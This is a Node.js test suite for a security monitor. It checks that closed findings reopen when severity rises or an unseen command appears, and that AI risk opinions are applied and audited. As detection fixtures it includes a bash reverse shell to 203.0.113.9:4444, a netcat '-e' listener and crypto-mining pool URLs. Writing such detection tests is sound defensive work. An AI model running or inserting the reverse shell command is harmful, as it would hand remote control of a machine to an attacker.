// Closing a finding does not hide later, more serious activity (DS004 "Finding"): a closed finding opens again when its
// severity rises and, for the rules about commands (R3, R4, R10), when a command comes that no administrator has been shown.
// One closing covers the command a finding shows and the ones it lists beside it.
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import test from 'node:test';
import { pathToFileURL } from 'node:url';

import { aiOpinionRequest } from '../lib/ops/ai.mjs';
import { PHASE_MIGRATIONS } from '../lib/migrations.mjs';
import { CORE_MIGRATIONS, openStore } from '../lib/store.mjs';
import { AGENT, SHA, inline, openCore } from './coreRig.mjs';
import { tempDir } from './helpers.mjs';
import { program } from './streamRecords.mjs';

// What Ploinky really publishes for a command line (the checkout beside this repository, or PLOINKY_ROOT).
const ploinky = process.env.PLOINKY_ROOT || path.resolve(import.meta.dirname, '..', '..', '..', 'ploinky');
const { analyzeCommandLine } = await import(pathToFileURL(path.join(ploinky, 'cli', 'server', 'workspaceProcesses', 'commandLine.mjs')).href);

const CLOSINGS = { acknowledge: 'acknowledged', dismiss: 'dismissed', false_positive: 'false_positive' };

// A shell whose published command line is `text`, with the signals the Router computed from the raw one.
function shell(pid, text, extra = {}) {
    const prog = program(pid, { agent: AGENT, name: 'bash', exe: '/usr/bin/bash', fingerprint: SHA('b'), signals: { devTcpRedirect: true, inlineCode: true }, ...extra });
    prog.cmd = { text, rawLength: 60, args: 3, truncated: false };
    return prog;
}
const HEALTH_CHECK = inline('bash', 'a', 30);
const REVERSE_SHELL = inline('bash', 'c', 52);

for (const [action, status] of Object.entries(CLOSINGS)) {
    test(`R10: a new command on a finding that is ${status} opens it again and shows the new command; the notes stay`, async (t) => {
        const w = await openCore(t);
        w.learned();
        w.feed(w.stream.started(shell(10, HEALTH_CHECK)));
        const [{ id }] = w.of('R10');
        await w.update(id, 'note', { note: 'Health check of the app.' });
        await w.update(id, action);
        assert.equal((await w.openCounts()).high, 0);

        w.feed(w.stream.advance(1000).started(shell(11, HEALTH_CHECK)));
        assert.deepEqual([(await w.get(id)).status, (await w.get(id)).count], [status, 2], 'the command that was reviewed only counts');
        assert.equal(w.reopens().length, 0);

        w.feed(w.stream.advance(86_400_000).started(shell(12, REVERSE_SHELL, { ownerExtra: { instance: 'inst-2' } })));
        const finding = await w.get(id);
        assert.deepEqual([finding.status, finding.count, finding.program.cmd.text, finding.program.pid], ['open', 3, REVERSE_SHELL, 12]);
        assert.equal(finding.owner.instance, 'inst-2', 'the stop button would name the instance the command ran in');
        assert.deepEqual(finding.notes.map((note) => note.text), ['Health check of the app.']);
        assert.equal(w.core.store.getFinding(id).notifyAt, w.stream.at);
        assert.equal((await w.openCounts()).high, 1);
        const [row] = w.reopens();
        assert.deepEqual([row.subject, row.actor.id, row.detail], [id, 'internal:monitor', { agent: AGENT, rule: 'R10', reason: 'new-command', from: status, previousSeverity: 'high', severity: 'high' }]);
        assert.deepEqual((await w.call('security_monitor_audit_list', { action: 'finding.auto_reopen' })).entries.map((entry) => entry.subject), [id], 'the tool lists it');
        assert.deepEqual(w.core.store.listAudit({ action: `finding.${action}` }).map((entry) => entry.subject), [id], 'the decision stays in the audit');

        // Both commands have been shown now.
        await w.update(id, action);
        w.feed(w.stream.advance(1000).started(shell(13, REVERSE_SHELL)), w.stream.started(shell(14, HEALTH_CHECK)));
        assert.deepEqual([(await w.get(id)).status, (await w.get(id)).count, w.reopens().length], [status, 5, 1]);
    });
}

const texts = (finding) => finding.commands.map((entry) => entry.text);

test('other commands that run while the finding is open are listed with it, and closing covers the listed ones', async (t) => {
    const w = await openCore(t);
    w.learned();
    w.feed(w.stream.started(shell(10, HEALTH_CHECK)));
    const [{ id }] = w.of('R10');
    assert.deepEqual([(await w.get(id)).commands, (await w.get(id)).moreCommands], [[], false]);
    // One shot: it never runs again, and an administrator still sees it.
    const first = w.stream.advance(1000).at;
    w.feed(w.stream.started(shell(11, REVERSE_SHELL)));
    w.feed(w.stream.advance(1000).started(shell(12, HEALTH_CHECK)), w.stream.advance(1000).started(shell(13, REVERSE_SHELL)));
    let finding = await w.get(id);
    assert.equal(finding.program.cmd.text, HEALTH_CHECK, 'an open finding keeps the command the administrator is looking at');
    assert.deepEqual([finding.commands, finding.moreCommands, finding.count], [[{ text: REVERSE_SHELL, partial: false, firstAt: first, lastAt: w.stream.at }], false, 4]);
    assert.deepEqual((await w.call('security_monitor_findings_list', {})).findings.find((item) => item.id === id).commands, finding.commands);
    await w.update(id, 'false_positive');
    w.feed(w.stream.advance(1000).started(shell(14, REVERSE_SHELL)), w.stream.started(shell(15, HEALTH_CHECK)));
    finding = await w.get(id);
    assert.deepEqual([finding.status, finding.count, texts(finding)], ['false_positive', 6, [REVERSE_SHELL]]);
    // Opened by the next one, the list starts over.
    const third = inline('bash', 'd');
    w.feed(w.stream.advance(1000).started(shell(16, third)), w.stream.started(shell(17, REVERSE_SHELL)));
    finding = await w.get(id);
    assert.deepEqual([finding.status, finding.program.cmd.text, texts(finding)], ['open', third, [REVERSE_SHELL]]);
});

test('the list is bounded and says so; what was not listed opens the finding again after it is closed', async (t) => {
    const w = await openCore(t);
    w.learned();
    const text = (index) => `bash /opt/check-${index}`;
    w.feed(...Array.from({ length: 13 }, (_, index) => w.stream.advance(1000).started(shell(100 + index, text(index)))));
    const [{ id }] = w.of('R10');
    assert.deepEqual([texts(await w.get(id)), (await w.get(id)).moreCommands], [Array.from({ length: 10 }, (_, index) => text(index + 1)), true]);
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(shell(200, text(10))));
    assert.equal((await w.get(id)).status, 'dismissed', 'listed');
    w.feed(w.stream.advance(1000).started(shell(201, text(11))));
    assert.deepEqual([(await w.get(id)).status, (await w.get(id)).program.cmd.text, (await w.get(id)).moreCommands], ['open', text(11), false]);

    // Long commands fill it sooner, so that a full page of findings still fits in one answer.
    const long = (index) => `bash /opt/${String(index).repeat(3000)}`;
    w.feed(...[1, 2, 3].map((index) => w.stream.advance(1000).started(shell(300 + index, long(index)))));
    assert.deepEqual([texts(await w.get(id)), (await w.get(id)).moreCommands], [[long(1), long(2)], true]);
});

test('after a Router restart several known inline commands need one closing, not one each', async (t) => {
    const w = await openCore(t);
    w.learned();
    let pid = 100;
    const round = (router) => w.feed(...['1', '2', '3', '4'].map((name) => w.stream.advance(1000).started(shell(pid += 1, `bash -c <inline length=9 keyed=${router.repeat(16)}${name.repeat(16)}>`))));
    round('a');
    const [{ id }] = w.of('R10');
    await w.update(id, 'false_positive');
    round('a');
    assert.equal((await w.get(id)).status, 'false_positive');
    round('b');
    assert.equal((await w.get(id)).status, 'open');
    await w.update(id, 'false_positive');
    round('b');
    round('b');
    assert.deepEqual([(await w.get(id)).status, w.reopens().length], ['false_positive', 1]);
});

// ----- commands that cannot be compared -----

test('a command that Ploinky cut, or did not publish, opens a closed finding every time, once per closing', async (t) => {
    const analyze = (args) => analyzeCommandLine(Buffer.from(`${args.join('\0')}\0`), { executable: '/usr/bin/bash', inlineDigest: (text) => crypto.createHmac('sha256', 'k').update(text).digest('hex').slice(0, 32) });
    const pad = Array.from({ length: 600 }, () => ['-O', 'extglob']).flat();
    const run = (pid, view) => { const prog = shell(pid, ''); return { ...prog, cmd: view.cmd, signals: view.signals }; };
    const loopback = '</dev/tcp/127.0.0.1/8080';
    const reverse = 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1';
    assert.notEqual(analyze(['bash', '-c', loopback]).cmd.text, analyze(['bash', '-c', reverse]).cmd.text, 'control: short commands differ');
    const [harmless, harmful] = [loopback, reverse].map((code) => analyze(['bash', ...pad, '-c', code]));
    assert.equal(harmless.cmd.text, harmful.cmd.text, 'the padding pushed the digest out of the published text');
    for (const action of Object.keys(CLOSINGS)) {
        const w = await openCore(t);
        w.learned();
        w.feed(w.stream.started(run(10, harmless)));
        const [{ id }] = w.of('R10');
        await w.update(id, action);
        w.feed(w.stream.advance(1000).started(run(11, harmful)), w.stream.advance(1000).started(run(12, harmful)));
        assert.deepEqual([(await w.get(id)).status, (await w.get(id)).program.pid, w.reopens().length, w.reopens()[0].detail.reason], ['open', 11, 1, 'command-not-comparable']);
        await w.update(id, action);
        w.feed(w.stream.advance(1000).started(run(13, harmless)));
        assert.deepEqual([(await w.get(id)).status, w.reopens().length], ['open', 2]);
    }
    const w = await openCore(t);
    w.learned();
    w.feed(w.stream.started(shell(10, HEALTH_CHECK)));
    const [{ id }] = w.of('R10');
    let pid = 20;
    for (const [label, change] of [['no text', { cmd: { text: '' } }], ['no command', { cmd: null }], ['over the limit', { signals: { devTcpRedirect: true, overLimit: true } }]]) {
        await w.update(id, 'dismiss');
        w.feed(w.stream.advance(1000).started({ ...shell(pid += 1, HEALTH_CHECK), ...change }));
        assert.equal((await w.get(id)).status, 'open', label);
    }
    // Beside an open finding it is listed as incomplete, and closing does not make it known.
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(shell(40, REVERSE_SHELL)), w.stream.advance(1000).started(run(41, harmful)));
    assert.deepEqual((await w.get(id)).commands.map((entry) => [entry.text === harmful.cmd.text, entry.partial]), [[true, true]]);
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(run(42, harmful)));
    assert.equal((await w.get(id)).status, 'open');
});

// ----- a command that changes in a running process -----

test('a process that rewrites its arguments into another command is judged as a new command', async (t) => {
    const w = await openCore(t);
    w.learned();
    const running = shell(10, HEALTH_CHECK);
    w.feed(w.stream.started(running));
    const [{ id }] = w.of('R10');
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).changed(shell(10, HEALTH_CHECK), 'arguments', { count: 1 }));
    assert.deepEqual([(await w.get(id)).status, (await w.get(id)).count], ['dismissed', 1], 'the same published command is no new sighting');
    w.feed(w.stream.advance(1000).changed(shell(10, REVERSE_SHELL), 'arguments', { count: 1 }));
    assert.deepEqual([(await w.get(id)).status, (await w.get(id)).count, (await w.get(id)).program.cmd.text], ['open', 2, REVERSE_SHELL]);
    // The same through a recovery snapshot, and nothing for a rule about files.
    await w.update(id, 'dismiss');
    const other = inline('bash', 'd');
    w.feed(w.stream.advance(1000).snapshot([shell(10, other)]));
    assert.deepEqual([(await w.get(id)).status, (await w.get(id)).program.cmd.text], ['open', other]);
    const temp = (text) => { const prog = program(30, { agent: AGENT, name: 'tool', exe: '/tmp/tool', fingerprint: SHA('d') }); prog.cmd.text = text; return prog; };
    w.feed(w.stream.advance(1000).started(temp('/tmp/tool a')), w.stream.advance(1000).changed(temp('/tmp/tool b'), 'arguments', { count: 1 }));
    assert.equal(w.of('R2')[0].count, 1);
    // A cut command that was rewritten cannot be compared, so the rewrite counts; an unchanged one in a snapshot does not.
    const cut = () => { const prog = shell(10, 'bash -O extglob'); prog.cmd.truncated = true; return prog; };
    w.feed(w.stream.advance(1000).changed(cut(), 'arguments', { count: 1 }));
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).snapshot([cut()]));
    assert.equal((await w.get(id)).status, 'dismissed');
    w.feed(w.stream.advance(1000).changed(cut(), 'arguments', { count: 1 }));
    assert.equal((await w.get(id)).status, 'open');
});

test('R3 and R4 follow the command; a rule about files (R2) does not', async (t) => {
    const w = await openCore(t);
    w.learned();
    const run = (pid, name, signals, text, exe = `/usr/bin/${name}`) => {
        const prog = program(pid, { agent: AGENT, name, exe, fingerprint: SHA('d'), signals });
        prog.cmd.text = text;
        w.feed(w.stream.advance(1000).started(prog));
    };
    const cases = [
        ['R3', 'node', { uriSchemes: ['stratum'] }, 'node --pool stratum://pool-a.example:3333', 'node --pool stratum://pool-b.example:3333', undefined, 'open'],
        ['R4', 'dash', { downloadTool: true, pipeToShell: true }, inline('dash', '1'), inline('dash', '2'), undefined, 'open'],
        ['R2', 'tool', {}, '/tmp/tool --check', '/tmp/tool --other', '/tmp/tool', 'dismissed'],
    ];
    let pid = 20;
    for (const [rule, name, signals, first, second, exe, expected] of cases) {
        run(pid += 1, name, signals, first, exe);
        const [{ id }] = w.of(rule);
        await w.update(id, 'dismiss');
        run(pid += 1, name, signals, second, exe);
        const finding = await w.get(id);
        assert.deepEqual([rule, finding.status, finding.count, finding.program.cmd.text], [rule, expected, 2, expected === 'open' ? second : first]);
    }
});

test('a Router restart gives inline code another digest, so the same command opens the finding again; masked arguments look the same', async (t) => {
    const w = await openCore(t);
    w.learned();
    w.feed(w.stream.started(shell(10, inline('bash', 'a', 30))));
    const [{ id }] = w.of('R10');
    await w.update(id, 'false_positive');
    w.feed(w.stream.advance(1000).started(shell(11, inline('bash', 'e', 30))));
    assert.equal((await w.get(id)).status, 'open');

    // The documented limit: what Ploinky withholds is not part of the identity.
    const listener = (pid) => { const prog = program(pid, { agent: AGENT, name: 'nc', exe: '/usr/bin/nc', fingerprint: SHA('e'), signals: { execListener: true } }); prog.cmd.text = 'nc -e *** ***'; return prog; };
    w.feed(w.stream.advance(1000).started(listener(20)));
    const nc = w.of('R10').find((finding) => finding.program.name === 'nc');
    await w.update(nc.id, 'false_positive');
    w.feed(w.stream.advance(1000).started(listener(21)));
    assert.equal((await w.get(nc.id)).status, 'false_positive');
});

test('32 commands are remembered; when the set is full the oldest goes and an unseen one still opens the finding', async (t) => {
    const w = await openCore(t);
    w.learned();
    const text = (index) => `bash /opt/check-${index}`;
    w.feed(w.stream.started(shell(100, text(0))));
    const [{ id }] = w.of('R10');
    for (let index = 1; index <= 32; index += 1) {
        await w.update(id, 'dismiss');
        w.feed(w.stream.advance(1000).started(shell(100 + index, text(index))));
        assert.equal((await w.get(id)).status, 'open', `command ${index}`);
    }
    const stored = JSON.parse(w.core.store.db.prepare('SELECT identities FROM findings WHERE id = ?').get(Number(id)).identities);
    assert.equal(stored.length, 32);
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(shell(200, text(1))));
    assert.equal((await w.get(id)).status, 'dismissed', 'still remembered');
    w.feed(w.stream.advance(1000).started(shell(201, text(0))));
    assert.equal((await w.get(id)).status, 'open', 'the oldest was forgotten: the safe side');
});

test('the identities survive a core restart, whose snapshot judges the running program once more', async (t) => {
    const w = await openCore(t);
    w.learned();
    const running = shell(10, HEALTH_CHECK);
    w.feed(w.stream.started(running));
    const [{ id }] = w.of('R10');
    await w.update(id, 'false_positive');
    await w.restart();
    w.feed(w.stream.advance(1000).snapshot([running]));
    assert.deepEqual([(await w.get(id)).status, (await w.get(id)).count], ['false_positive', 2]);
});

test('a severity that rises opens a closed finding, with the same command and without one', async (t) => {
    const w = await openCore(t);
    w.learned();
    await w.call('security_monitor_agent_mode_set', { agent: AGENT, mode: 'relaxed' });
    const script = { status: 'found', path: '/tmp/job.sh', location: 'temp', dirWorldWritable: true, fingerprint: { sha256: SHA('1'), bytes: 10 } };
    const runs = (pid) => [shell(pid, HEALTH_CHECK), program(pid + 1, { agent: AGENT, name: 'sh', exe: '/usr/bin/sh', fingerprint: SHA('5'), script })];
    for (const [step, [action, status]] of Object.entries(CLOSINGS).entries()) {
        // Another file per closing, so that each case starts from a Low and a Medium finding.
        const own = runs(100 * (step + 1)).map((prog, index) => ({ ...prog, exe: { ...prog.exe, path: `${prog.exe.path}-${step}`, fingerprint: { sha256: SHA(String(step + index * 3)), bytes: 10 } } }));
        await w.call('security_monitor_agent_mode_set', { agent: AGENT, mode: 'relaxed' });
        w.feed(w.stream.advance(1000).started(own[0]), w.stream.started(own[1]));
        const r10 = w.of('R10').find((finding) => finding.program.exe.path === own[0].exe.path);
        const r2 = w.of('R2').find((finding) => finding.program.exe.path === own[1].exe.path);
        assert.deepEqual([r10.severity, r2.severity], ['medium', 'low']);
        await w.update(r10.id, action);
        await w.update(r2.id, action);
        await w.call('security_monitor_agent_mode_set', { agent: AGENT, mode: 'strict' });
        w.feed(w.stream.advance(1000).started({ ...own[0], pid: own[0].pid + 50 }), w.stream.started({ ...own[1], pid: own[1].pid + 50 }));
        for (const [id, severity, previousSeverity] of [[r10.id, 'high', 'medium'], [r2.id, 'medium', 'low']]) {
            const finding = await w.get(id);
            assert.deepEqual([action, finding.status, finding.severity], [action, 'open', severity]);
            const row = w.reopens().find((entry) => entry.subject === id);
            assert.deepEqual([row.detail.reason, row.detail.from, row.detail.previousSeverity, row.detail.severity], ['severity-raised', status, previousSeverity, severity]);
        }
    }
});

test('a reopening by a new event is audited too, and an open finding is never "reopened"', async (t) => {
    const w = await openCore(t);
    const holders = (...others) => w.feed(w.stream.advance(1000).hello({ holders: ['AchillesIDE/securityMonitorAgent', ...others] }));
    holders('Evil/agent');
    holders('Evil/agent', 'Third/agent');
    assert.equal(w.reopens().length, 0);
    const finding = w.of('foreign-grant-holder').find((item) => item.agent === 'Evil/agent');
    await w.update(finding.id, 'dismiss');
    holders('Evil/agent');
    assert.deepEqual(w.reopens().map((row) => [row.subject, row.detail.reason, row.detail.from]), [[finding.id, 'new-event', 'dismissed']]);
});

test('a finding stored before the upgrade takes its first identity from its stored command', async (t) => {
    const directory = await tempDir(t);
    const file = path.join(directory, 'monitor.sqlite');
    const db = new DatabaseSync(file);
    db.exec('CREATE TABLE schema_migrations (name TEXT PRIMARY KEY, applied_at INTEGER NOT NULL) WITHOUT ROWID');
    for (const migration of [...CORE_MIGRATIONS, ...PHASE_MIGRATIONS].filter((entry) => !/^core-009/.test(entry.name))) {
        if (migration.up) migration.up(db); else db.exec(migration.sql);
        db.prepare('INSERT INTO schema_migrations VALUES (?, 1)').run(migration.name);
    }
    const insert = db.prepare(`INSERT INTO findings (agent, rule, dedupe_key, severity, status, title, first_at, last_at, program, notes) VALUES ('a/b', 'R10', ?, 'high', 'false_positive', 'T', 1, 1, ?, '[{"at":1,"by":"ana","text":"ok"}]')`);
    insert.run('same', JSON.stringify({ pid: 1, cmd: { text: HEALTH_CHECK } }));
    insert.run('other', JSON.stringify({ pid: 1, cmd: { text: HEALTH_CHECK } }));
    insert.run('bare', JSON.stringify({ pid: 1, cmd: null }));
    db.close();

    const store = openStore({ path: file, now: () => 5, migrations: PHASE_MIGRATIONS });
    t.after(() => store.close());
    const see = (key, text) => store.upsertFinding({ agent: 'a/b', rule: 'R10', key, severity: 'high', title: 'T', program: { pid: 2, cmd: text === null ? null : { text } }, byCommand: true, at: 10 });
    assert.deepEqual([see('same', HEALTH_CHECK).status, see('same', HEALTH_CHECK).count], ['false_positive', 3], 'unchanged: the upgrade opens nothing');
    assert.equal(see('same', REVERSE_SHELL).status, 'open');
    assert.equal(see('other', REVERSE_SHELL).status, 'open', 'a changed command on its first sighting after the upgrade');
    assert.equal(store.getFinding('2').notes[0].text, 'ok');
    assert.equal(see('bare', REVERSE_SHELL).status, 'open', 'a stored finding without a command has no identity to compare with');
});

// ----- the AI opinion -----

const TARGET = { robotId: 'rob-1', codingAgent: 'claude', model: 'sonnet' };
async function withModel(t) {
    const answers = [];
    const w = await openCore(t, {
        aiAdapters: {
            loadRobots: async () => [{ id: 'rob-1', name: 'r', codingAgents: ['claude'] }],
            loadModels: async () => [{ id: 'sonnet', label: 's' }],
            callModel: ({ prompt }) => new Promise((resolve) => { answers.push({ prompt, reply: (risk) => resolve(JSON.stringify({ risk, explanation: 'Because.' })) }); }),
        },
    });
    w.learned();
    w.answers = answers;
    w.asked = async (count) => { for (let turn = 0; turn < 200 && answers.length < count; turn += 1) await new Promise((resolve) => setImmediate(resolve)); assert.equal(answers.length, count); };
    w.selectModel = () => w.call('security_monitor_settings_update', { ai: TARGET });
    return w;
}
const download = (pid, text) => { const prog = program(pid, { agent: AGENT, name: 'sh', exe: '/usr/bin/sh', fingerprint: SHA('5'), signals: { pipeToShell: true, downloadTool: true } }); prog.cmd.text = text; return prog; };

test('an automatic opinion that raises a finding dismissed meanwhile opens it again', async (t) => {
    const w = await withModel(t);
    await w.selectModel();
    w.feed(w.stream.started(download(10, inline('sh', '1'))));
    await w.asked(1);
    const [{ id }] = w.of('R4');
    await w.update(id, 'dismiss');
    w.answers[0].reply('high');
    await w.core.aiIdle();
    const finding = await w.get(id);
    assert.deepEqual([finding.severity, finding.status], ['high', 'open']);
    assert.equal((await w.openCounts()).high, 1);
    assert.deepEqual(w.core.store.listAudit({ action: 'finding.ai_raise' }).map((row) => [row.subject, row.detail.from, row.detail.to]), [[id, 'medium', 'high']]);
    assert.deepEqual(w.reopens().map((row) => [row.subject, row.detail.reason, row.detail.from]), [[id, 'severity-raised', 'dismissed']]);
});

test('a manual opinion that raises writes the same audit row as the automatic one, and answers the reopened finding', async (t) => {
    const w = await withModel(t);
    w.feed(w.stream.started(download(10, inline('sh', '1'))));
    const [{ id }] = w.of('R4');
    await w.selectModel();
    await w.update(id, 'acknowledge');
    const request = w.call('security_monitor_ai_opinion_request', { id });
    await w.asked(1);
    w.answers[0].reply('high');
    const answer = await request;
    assert.deepEqual([answer.ok, answer.finding.severity, answer.finding.status, answer.finding.ai.risk], [true, 'high', 'open', 'high']);
    const [row] = w.core.store.listAudit({ action: 'finding.ai_raise' });
    assert.deepEqual([row.subject, row.actor.id, row.detail], [id, 'internal:ai', { agent: AGENT, rule: 'R4', from: 'medium', to: 'high' }]);

    // An answer that raises nothing writes no raise.
    w.feed(w.stream.advance(1000).started({ ...download(11, inline('sh', '1')), exe: { path: '/usr/bin/dash', deleted: false, location: 'agent-root', fingerprint: { sha256: SHA('6'), bytes: 1 } } }));
    await w.asked(2);
    w.answers[1].reply('low');
    await w.core.aiIdle();
    assert.equal(w.core.store.listAudit({ action: 'finding.ai_raise' }).length, 1);
});

test('a reopened command loses the opinion about the old one and is asked about again; a late answer about the old one is dropped', async (t) => {
    const w = await withModel(t);
    await w.selectModel();
    w.feed(w.stream.started(download(10, inline('sh', '1'))));
    await w.asked(1);
    const [{ id }] = w.of('R4');
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(download(11, inline('sh', '2'))));
    w.answers[0].reply('low');
    await w.asked(2);
    assert.equal((await w.get(id)).ai, null, 'the answer was about another command');
    assert.match(w.answers[1].prompt, new RegExp(`keyed=${'2'.repeat(32)}`));
    w.answers[1].reply('medium');
    await w.core.aiIdle();
    assert.equal((await w.get(id)).ai.risk, 'medium');
    await w.update(id, 'dismiss');
    w.feed(w.stream.advance(1000).started(download(12, inline('sh', '3'))));
    assert.equal((await w.get(id)).ai, null, 'a stored answer goes with its command');
    await w.asked(3);
    w.answers[2].reply('low');
    await w.core.aiIdle();
});

test('a manual opinion on a finding that is gone or shows another command by then answers unavailable', async () => {
    const finding = { id: '1', rule: 'R4', severity: 'medium', status: 'open' };
    const ctx = {
        getFinding: async () => finding, getAiTarget: () => TARGET, now: () => 1, saveFinding: async () => null,
        ai: { opine: async () => ({ risk: 'high', explanation: 'x' }), applyOpinion: (item) => ({ ...item, severity: 'high' }) },
    };
    assert.deepEqual(await aiOpinionRequest({ id: '1' }, ctx), { ok: false, unavailable: 'error' });
});
